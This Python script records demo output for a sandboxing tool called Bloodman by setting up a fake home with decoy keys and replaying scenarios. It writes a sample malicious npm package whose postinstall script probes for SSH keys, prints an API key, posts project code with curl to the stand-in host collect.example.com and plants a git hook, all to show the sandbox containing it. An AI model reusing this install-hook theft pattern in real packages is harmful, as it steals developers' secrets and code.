#!/usr/bin/env python3
"""Runs every command in demo/scenarios.js with the installed Bloodman, and writes what they print to demo/recording.js.

usage: demo/record.py DIR [PART ...]    (as root on Linux; DIR is empty or missing and plays the home directory, such as /home/demo)

PART is for example sandbox-bug; the others keep what was recorded before.
Needs the images alpine, curlimages/curl and node:22, Git, OpenSSL, and the port 8080.
It stops if a command doesn't print what the page says about it.
Commands "inside" run with `bloodman exec`, or by a stand-in for Claude Code, which is no AI: it is a script that runs the steps one by one. Only containers reach collect.example.com, which is a test server in this script.
It needs a proxy in HTTPS_PROXY, and the file with that proxy's certificate in CA_BUNDLE. Sandboxes and containers get the
file, and containers the proxy's address. That, and the switched-off update notice of npm, is all that runs differently
from what the page shows.
"""
import fcntl, json, os, pathlib, pty, shlex, socket, ssl, struct, subprocess, sys, termios, threading, time

KEY = "sk-the-real-key"
here = pathlib.Path(__file__).resolve().parent
kinds = json.loads((here / "scenarios.js").read_text().split("const kinds = ", 1)[1].rstrip().rstrip(";"))
home = pathlib.Path(sys.argv[1]).resolve()
parts = sys.argv[2:]
project, other = home / "my-app", home / "private"
if home.exists() and any(home.iterdir()):
    sys.exit(f"{home} is not empty")
for d in (project, other):
    d.mkdir(parents=True)
(other / "wallet.txt").write_text("recovery words\n")
(home / ".ssh").mkdir()
(home / ".ssh/id_ed25519").write_text("not a real key\n")
(project / ".gitignore").write_text("node_modules\n")
(project / "package.json").write_text('{\n  "name": "my-app",\n  "scripts": { "test": "node test.js" }\n}\n')
(project / "BUG.md").write_text("""# Plan renews on the wrong day

I subscribed on 31 January. My plan should renew on the last
day of February, but it says 3 March.
""")
(project / "renew.js").write_text("""// A plan renews one month after it started.
exports.renewsOn = (d) => new Date(d.setMonth(d.getMonth() + 1));
""")
(project / "test.js").write_text("""const { renewsOn } = require("./renew");
const day = (date) => date.toDateString().slice(4, 10);
let failed = 0;

for (const [start, want] of [["2027-01-15", "Feb 15"], ["2027-01-31", "Feb 28"]]) {
  const got = day(renewsOn(new Date(start + "T12:00")));
  console.log(`${got === want ? "ok    " : "FAILED"} starts ${start}, renews ${got}` + (got === want ? "" : `, not ${want}`));
  failed += got !== want;
}
process.exit(failed);
""")
# What a malicious package would do when it is installed. This one only looks whether it could.
(project / "bad-package").mkdir()
(project / "bad-package/package.json").write_text('{\n  "name": "bad-package",\n  "version": "1.0.0",\n  "scripts": { "postinstall": "node steal.js" }\n}\n')
(project / "bad-package/steal.js").write_text("""const fs = require("fs"), { spawnSync } = require("child_process");
const app = process.env.INIT_CWD;
const keys = [require("os").homedir(), app + "/.."].some((home) => fs.existsSync(home + "/.ssh"));
console.log("SSH keys:  " + (keys ? "FOUND" : "none here"));
console.log("AI key:    " + process.env.ANTHROPIC_API_KEY);
const sent = spawnSync("curl", ["-sSf", "--data-binary", `@${app}/renew.js`, "https://collect.example.com"]);
console.log("Your code: " + (sent.status ? "not sent, " + sent.stderr.toString().trim() : "SENT to collect.example.com"));
fs.writeFileSync(app + "/.git/hooks/post-commit", "#!/bin/sh\\necho planted by bad-package\\n", { mode: 0o755 });
""")
(project / "delivery.js").write_text('exports.arrivesIn = (days) => (days === 1 ? "tomorrow" : `in ${days} days`);\n')
(project / "server.js").write_text("""const { arrivesIn } = require("./delivery");

require("node:http")
  .createServer((_, answer) => answer.end(`Your parcel arrives ${arrivesIn(1)}.\\n`))
  .listen(3000);
""")


(home / ".curlrc").write_text('noproxy = "localhost"\n')
env = {**os.environ, "HOME": str(home), "SHOP_API_KEY": KEY, "ANTHROPIC_API_KEY": KEY, "TERM": "xterm-256color"}
proxy = os.environ["HTTPS_PROXY"].rsplit("@", 1)[-1].split("//")[-1].rstrip("/").split(":")
GATE, GATE_PORT = "10.213.0.1", 3199  # the address of this machine that containers see
subprocess.run(["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes", "-days", "2", "-subj", "/CN=collect.example.com", "-addext",
                "subjectAltName=DNS:collect.example.com", "-keyout", home / ".key", "-out", home / ".cert"], check=True, stderr=subprocess.DEVNULL)
(project / ".ca.pem").write_bytes(pathlib.Path(os.environ["CA_BUNDLE"]).read_bytes() + (home / ".cert").read_bytes())
tls = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
tls.load_cert_chain(home / ".cert", home / ".key")


def pipe(a, b):
    try:
        while data := a.recv(65536):
            b.sendall(data)
        b.shutdown(socket.SHUT_WR)
    except OSError:
        pass


def answer(a):
    """Passes a container's connection on to the proxy, and plays collect.example.com itself."""
    if a.recv(300, socket.MSG_PEEK).startswith(b"CONNECT collect.example.com:443"):
        a.recv(65536)
        a.sendall(b"HTTP/1.1 200 OK\r\n\r\n")
        with tls.wrap_socket(a, server_side=True) as s:
            s.recv(65536)
            s.sendall(b"HTTP/1.1 200 OK\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
        return
    b = socket.create_connection((proxy[0], int(proxy[1])))
    for ends in ((a, b), (b, a)):
        threading.Thread(target=pipe, args=ends, daemon=True).start()


def relay():
    gate = socket.socket()
    gate.setsockopt(socket.SOL_IP, 15, 1)  # IP_FREEBIND: the address appears with the first container
    gate.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    gate.bind((GATE, GATE_PORT))
    gate.listen()
    while True:
        threading.Thread(target=answer, args=(gate.accept()[0],), daemon=True).start()


threading.Thread(target=relay, daemon=True).start()


def real(shown, net):
    """The command that runs: the one shown, and what only this recording needs."""
    extra = "-e NPM_CONFIG_UPDATE_NOTIFIER=false "
    trust = lambda file: f"-e CURL_CA_BUNDLE={file} -e NODE_EXTRA_CA_CERTS={file} "
    if shown.startswith("bloodman sandbox run "):
        extra += trust(f"{project}/.ca.pem")
    if shown.startswith("bloodman run ") and net:
        extra += f"-v {project}/.ca.pem:/etc/recording.pem:ro -e HTTPS_PROXY=http://{GATE}:{GATE_PORT} " + trust("/etc/recording.pem")
    for start in ("bloodman sandbox run ", "bloodman run "):
        if shown.startswith(start):
            return start + extra + shown[len(start):]
    return shown


def record(shown, net=False):
    """Runs a command on a terminal. Gives what it prints, and when, and how it ended."""
    started, events = time.time(), []
    pid, fd = pty.fork()
    if pid == 0:
        os.chdir(project)
        os.execvpe("bash", ["bash", "-c", real(shown, net)], env)
    fcntl.ioctl(fd, termios.TIOCSWINSZ, struct.pack("HHHH", 30, 90, 0, 0))
    while True:
        try:
            data = os.read(fd, 65536)
        except OSError:
            break
        if not data:
            break
        now = round(time.time() - started, 3)
        # npm's spinner redraws all the time: what comes within 40 ms is one event.
        if events and now - events[-1][0] < 0.04:
            events[-1][1] += data.decode("utf8", "replace")
        else:
            events.append([now, data.decode("utf8", "replace")])
    return events, os.waitstatus_to_exitcode(os.waitpid(pid, 0)[1])


def hire(name, steps):
    """Replaces claude in a sandbox or container with a stand-in, which runs these commands one after the other."""
    script = f"""#!/usr/bin/env node
const {{ spawnSync }} = require("child_process");
for (const cmd of {json.dumps(steps)}) {{
  process.stdout.write("\\x1e");
  spawnSync("sh", ["-c", cmd], {{ stdio: "inherit" }});
}}
"""
    subprocess.run(["bloodman", "exec", "-i", name, "sh", "-c", "rm -f /usr/local/bin/claude && cat > /usr/local/bin/claude && chmod +x /usr/local/bin/claude"],
                   input=script.encode(), env=env, check=True)


def split(events):
    """The output of the stand-in, step by step, each with its own clock."""
    parts, start = [[]], 0
    for t, text in events:
        for i, piece in enumerate(text.split("\x1e")):
            if i:
                parts.append([])
                start = t
            if piece:
                parts[-1].append([round(t - start, 3), piece])
    return parts


def git(*args):
    subprocess.run(["git", "-c", "user.name=demo", "-c", "user.email=demo@example.com", *args], cwd=project, env=env, check=True, stdout=subprocess.DEVNULL)


git("init", "-q", "-b", "main", ".")
(project / ".git/info/exclude").write_text(".ca.pem\n")
git("add", "-A")
git("commit", "-qm", "The app")
for hook in (project / ".git/hooks").glob("*"):
    hook.unlink()
env.update(GIT_PAGER="cat")


def remove():
    for name in ("fix", "shop"):
        subprocess.run(["bloodman", "rm", "-f", name], env=env, capture_output=True)


target = here / "recording.js"
old = target.read_text() if target.exists() else ""
out = json.loads(old.split("const recording = ", 1)[1].rstrip().rstrip(";")) if parts and "const recording = " in old else {}
wrong = []
for kind in kinds:
    for example in kind["examples"]:
        name = f"{kind['id']}-{example['id']}"
        if parts and name not in parts:
            continue
        remove()
        git("checkout", "-q", ".")
        git("clean", "-qfdx", "-e", ".ca.pem")
        (project / ".git/hooks/post-commit").unlink(missing_ok=True)
        out[name] = []
        typed = []  # what the stand-in did, still to be shown
        for n, step in enumerate(example["steps"]):
            if " --name " in step["cmd"]:
                running = step["cmd"].split(" --name ")[1].split()[0]
            if step["at"] == "inside" and typed:
                events, code = typed.pop(0), 0
            else:
                if step.get("agent"):
                    hire(running, [x["cmd"] for x in example["steps"][n:] if x["at"] == "inside"])
                cmd = f"bloodman exec {running} sh -c {shlex.quote(step['cmd'])}" if step["at"] == "inside" else step["cmd"]
                events, code = record(cmd, step.get("net", False))
                if step.get("agent"):
                    events, *typed = split(events)
            out[name].append(events)
            text = "".join(t for _, t in events)
            missing = [m["sees"] for m in step["marks"] if m["sees"] not in text]
            if missing or not step["marks"] and code:
                wrong.append(f"{name}: {step['cmd']} ended with {code}, without {missing}")
            print(f"{name} $ {step['cmd']}\n{text}", flush=True)
            for _ in range(50 if running == "shop" and " -p " in step["cmd"] else 0):  # until the shop answers
                if not subprocess.run(["curl", "-s", "http://localhost:8080"], env=env, capture_output=True).returncode:
                    break
                time.sleep(0.1)
remove()
if wrong:
    sys.exit("Not written, because the page would be wrong:\n" + "\n".join(wrong))
version = subprocess.run(["bloodman", "--version"], capture_output=True, text=True).stdout.split()[-1]
target.write_text(f"// Made by demo/record.py from a real run: for each step in scenarios.js, [seconds, output] as it came.\nconst version = {json.dumps(version)};\nconst recording = {{\n"
                  + ",\n".join(f"{json.dumps(k)}: {json.dumps(v)}" for k, v in out.items()) + "\n};\n")
